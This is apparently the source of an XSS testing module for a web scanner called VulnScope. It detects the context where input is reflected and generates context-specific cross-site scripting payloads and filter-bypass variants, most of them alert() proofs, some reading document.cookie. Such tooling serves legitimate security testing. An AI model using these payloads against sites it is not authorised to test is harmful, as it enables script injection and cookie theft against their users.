// VulnScope - XSS Testing Module
// Advanced XSS detection and exploitation techniques

class XSSModule {
  constructor(scanner) {
    this.scanner = scanner;
    this.contextAnalyzers = new Map();
    this.initContextAnalyzers();
  }

  // Initialize context-specific analyzers
  initContextAnalyzers() {
    this.contextAnalyzers.set('html', new HTMLContextAnalyzer());
    this.contextAnalyzers.set('attribute', new AttributeContextAnalyzer());
    this.contextAnalyzers.set('javascript', new JavaScriptContextAnalyzer());
    this.contextAnalyzers.set('url', new URLContextAnalyzer());
    this.contextAnalyzers.set('css', new CSSContextAnalyzer());
  }

  // Detect injection context from response
  detectContext(input, response) {
    const contexts = [];
    const lowerResponse = response.toLowerCase();
    const lowerInput = input.toLowerCase();
    
    // Find all occurrences
    let pos = 0;
    while ((pos = lowerResponse.indexOf(lowerInput, pos)) !== -1) {
      const context = this.analyzePosition(response, pos, input);
      contexts.push(context);
      pos += 1;
    }

    return contexts;
  }

  // Analyze injection position
  analyzePosition(html, position, input) {
    const before = html.substring(Math.max(0, position - 100), position);
    const after = html.substring(position + input.length, position + input.length + 100);
    
    // Check if inside HTML tag
    const lastOpenTag = before.lastIndexOf('<');
    const lastCloseTag = before.lastIndexOf('>');
    
    if (lastOpenTag > lastCloseTag) {
      // Inside a tag
      const tagContent = before.substring(lastOpenTag);
      
      // Check if inside attribute value
      const doubleQuote = tagContent.lastIndexOf('"');
      const singleQuote = tagContent.lastIndexOf("'");
      const equals = tagContent.lastIndexOf('=');
      
      if (equals > -1 && (doubleQuote > equals || singleQuote > equals)) {
        return {
          type: 'attribute',
          quote: doubleQuote > singleQuote ? '"' : "'",
          tag: this.extractTagName(tagContent),
          attribute: this.extractAttributeName(tagContent)
        };
      }
      
      return {
        type: 'tag',
        tag: this.extractTagName(tagContent)
      };
    }
    
    // Check if inside script tag
    const lastScriptOpen = before.toLowerCase().lastIndexOf('<script');
    const lastScriptClose = before.toLowerCase().lastIndexOf('</script');
    
    if (lastScriptOpen > lastScriptClose) {
      // Inside script
      return {
        type: 'javascript',
        inString: this.detectJSStringContext(before)
      };
    }
    
    // Check if inside style tag
    const lastStyleOpen = before.toLowerCase().lastIndexOf('<style');
    const lastStyleClose = before.toLowerCase().lastIndexOf('</style');
    
    if (lastStyleOpen > lastStyleClose) {
      return { type: 'css' };
    }
    
    // Plain HTML context
    return { type: 'html' };
  }

  // Extract tag name from partial tag content
  extractTagName(tagContent) {
    const match = tagContent.match(/<(\w+)/);
    return match ? match[1].toLowerCase() : 'unknown';
  }

  // Extract attribute name
  extractAttributeName(tagContent) {
    const match = tagContent.match(/(\w+)\s*=\s*["'][^"']*$/);
    return match ? match[1].toLowerCase() : 'unknown';
  }

  // Detect JavaScript string context
  detectJSStringContext(before) {
    const lines = before.split('\n');
    const lastLine = lines[lines.length - 1];
    
    let inString = false;
    let stringChar = null;
    let escaped = false;
    
    for (const char of lastLine) {
      if (escaped) {
        escaped = false;
        continue;
      }
      
      if (char === '\\') {
        escaped = true;
        continue;
      }
      
      if (!inString && (char === '"' || char === "'" || char === '`')) {
        inString = true;
        stringChar = char;
      } else if (inString && char === stringChar) {
        inString = false;
        stringChar = null;
      }
    }
    
    return inString ? stringChar : null;
  }

  // Generate context-specific payloads
  generatePayloads(context) {
    const analyzer = this.contextAnalyzers.get(context.type);
    if (analyzer) {
      return analyzer.generatePayloads(context);
    }
    return [];
  }

  // Test for filter bypass
  async testFilterBypass(input, blocked, context) {
    const bypassPayloads = [];
    
    // Case variation
    if (blocked.includes('<script>')) {
      bypassPayloads.push('<ScRiPt>alert(1)</ScRiPt>');
      bypassPayloads.push('<SCRIPT>alert(1)</SCRIPT>');
    }
    
    // Encoding bypasses
    bypassPayloads.push(this.urlEncode(input));
    bypassPayloads.push(this.htmlEncode(input));
    bypassPayloads.push(this.unicodeEncode(input));
    bypassPayloads.push(this.hexEncode(input));
    
    // Null byte injection
    bypassPayloads.push(input.replace('<', '<\x00'));
    
    // Tag mutation
    bypassPayloads.push(input.replace('<script>', '<script >'));
    bypassPayloads.push(input.replace('<script>', '<script\t>'));
    bypassPayloads.push(input.replace('<script>', '<script\n>'));
    bypassPayloads.push(input.replace('<script>', '<script/>'));
    
    // Attribute event handler alternatives
    const eventHandlers = [
      'onafterprint', 'onbeforeprint', 'onbeforeunload', 'onerror',
      'onhashchange', 'onload', 'onmessage', 'onoffline', 'ononline',
      'onpagehide', 'onpageshow', 'onpopstate', 'onresize', 'onstorage',
      'onunload', 'onblur', 'onchange', 'oncontextmenu', 'onfocus',
      'oninput', 'oninvalid', 'onreset', 'onsearch', 'onselect', 'onsubmit',
      'onkeydown', 'onkeypress', 'onkeyup', 'onclick', 'ondblclick',
      'onmousedown', 'onmousemove', 'onmouseout', 'onmouseover',
      'onmouseup', 'onmousewheel', 'onwheel', 'ondrag', 'ondragend',
      'ondragenter', 'ondragleave', 'ondragover', 'ondragstart', 'ondrop',
      'onscroll', 'oncopy', 'oncut', 'onpaste', 'onabort', 'oncanplay',
      'oncanplaythrough', 'oncuechange', 'ondurationchange', 'onemptied',
      'onended', 'onloadeddata', 'onloadedmetadata', 'onloadstart',
      'onpause', 'onplay', 'onplaying', 'onprogress', 'onratechange',
      'onseeked', 'onseeking', 'onstalled', 'onsuspend', 'ontimeupdate',
      'onvolumechange', 'onwaiting', 'ontoggle', 'onanimationend',
      'onanimationiteration', 'onanimationstart', 'ontransitionend'
    ];
    
    eventHandlers.forEach(handler => {
      bypassPayloads.push(`<img src=x ${handler}=alert(1)>`);
      bypassPayloads.push(`<svg ${handler}=alert(1)>`);
      bypassPayloads.push(`<body ${handler}=alert(1)>`);
    });
    
    return bypassPayloads;
  }

  // Encoding methods
  urlEncode(str) {
    return encodeURIComponent(str);
  }

  htmlEncode(str) {
    return str.split('').map(c => `&#${c.charCodeAt(0)};`).join('');
  }

  unicodeEncode(str) {
    return str.split('').map(c => `\\u${c.charCodeAt(0).toString(16).padStart(4, '0')}`).join('');
  }

  hexEncode(str) {
    return str.split('').map(c => `\\x${c.charCodeAt(0).toString(16).padStart(2, '0')}`).join('');
  }
}

// HTML Context Analyzer
class HTMLContextAnalyzer {
  generatePayloads(context) {
    return [
      '<script>alert(1)</script>',
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<body onload=alert(1)>',
      '<input onfocus=alert(1) autofocus>',
      '<marquee onstart=alert(1)>',
      '<video src=x onerror=alert(1)>',
      '<audio src=x onerror=alert(1)>',
      '<details open ontoggle=alert(1)>',
      '<math><maction actiontype="statusline#" xlink:href="javascript:alert(1)">click',
      '<table><tr><td background="javascript:alert(1)">',
      '<object data="javascript:alert(1)">',
      '<embed src="javascript:alert(1)">',
      '<iframe src="javascript:alert(1)">',
      '<a href="javascript:alert(1)">click</a>',
      '<form action="javascript:alert(1)"><input type=submit>',
      '<isindex action="javascript:alert(1)" type=submit>',
      '<base href="javascript:alert(1)//">',
      '<link rel="import" href="data:text/html,<script>alert(1)</script>">',
      '<xss onclick=alert(1)>click me</xss>',
      '<x]teleport id=x onfocus=alert(1) tabindex=1>',
    ];
  }
}

// Attribute Context Analyzer  
class AttributeContextAnalyzer {
  generatePayloads(context) {
    const quote = context.quote || '"';
    const breakout = quote === '"' ? '"' : "'";
    
    return [
      `${breakout} onclick=alert(1) x=${breakout}`,
      `${breakout} onfocus=alert(1) autofocus x=${breakout}`,
      `${breakout} onmouseover=alert(1) x=${breakout}`,
      `${breakout}><script>alert(1)</script>`,
      `${breakout}><img src=x onerror=alert(1)>`,
      `${breakout}><svg onload=alert(1)>`,
      `javascript:alert(1)`,
      `javascript:alert(document.domain)`,
      `${breakout} style=animation-name:x onanimationend=alert(1) x=${breakout}`,
      `${breakout} accesskey=x onclick=alert(1) x=${breakout}`,
      // For href attributes
      `javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>`,
      // For event handler attributes
      `alert(1)`,
      `alert(document.domain)`,
      `alert(document.cookie)`,
    ];
  }
}

// JavaScript Context Analyzer
class JavaScriptContextAnalyzer {
  generatePayloads(context) {
    const inString = context.inString;
    
    if (inString === "'") {
      return [
        `'-alert(1)-'`,
        `'-alert(1)//`,
        `\\'-alert(1)//`,
        `</script><script>alert(1)</script>`,
        `';alert(1)//`,
        `\\';alert(1)//`,
        `'+alert(1)+'`,
        `'*alert(1)*'`,
        `'-eval(atob('YWxlcnQoMSk='))-'`,
      ];
    }
    
    if (inString === '"') {
      return [
        `"-alert(1)-"`,
        `"-alert(1)//`,
        `\\"-alert(1)//`,
        `</script><script>alert(1)</script>`,
        `";alert(1)//`,
        `\\";alert(1)//`,
        `"+alert(1)+"`,
        `"*alert(1)*"`,
      ];
    }
    
    if (inString === '`') {
      return [
        '${alert(1)}',
        '`-alert(1)-`',
        '${constructor.constructor("alert(1)")()}',
        '\\${alert(1)}',
      ];
    }
    
    // Not in string
    return [
      `</script><script>alert(1)</script>`,
      `</script><svg onload=alert(1)>`,
      `;alert(1)//`,
      `\n;alert(1)//`,
      `<!--<script>`,
      `-->alert(1)<!--`,
    ];
  }
}

// URL Context Analyzer
class URLContextAnalyzer {
  generatePayloads(context) {
    return [
      'javascript:alert(1)',
      'javascript:alert(document.domain)',
      'data:text/html,<script>alert(1)</script>',
      'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
      'javascript:/*--></title></style></textarea></script></xmp><svg/onload=alert(1)>',
      '#javascript:alert(1)',
      '?javascript:alert(1)',
      'javascript:alert(1)//',
      'javascript:alert(1)?',
      'javascript:alert(1)#',
      'jAvAsCrIpT:alert(1)',
      'JaVaScRiPt:alert(1)',
      'javascript\n:alert(1)',
      'javascript\t:alert(1)',
      'javascript\r:alert(1)',
      ' javascript:alert(1)',
      '\tjavascript:alert(1)',
      '\njavascript:alert(1)',
    ];
  }
}

// CSS Context Analyzer
class CSSContextAnalyzer {
  generatePayloads(context) {
    return [
      `</style><script>alert(1)</script>`,
      `</style><img src=x onerror=alert(1)>`,
      `expression(alert(1))`,
      `url(javascript:alert(1))`,
      `behavior:url(xss.htc)`,
      `-moz-binding:url(xss.xml#xss)`,
    ];
  }
}

// Export module
window.__vulnscope_xss_module = XSSModule;
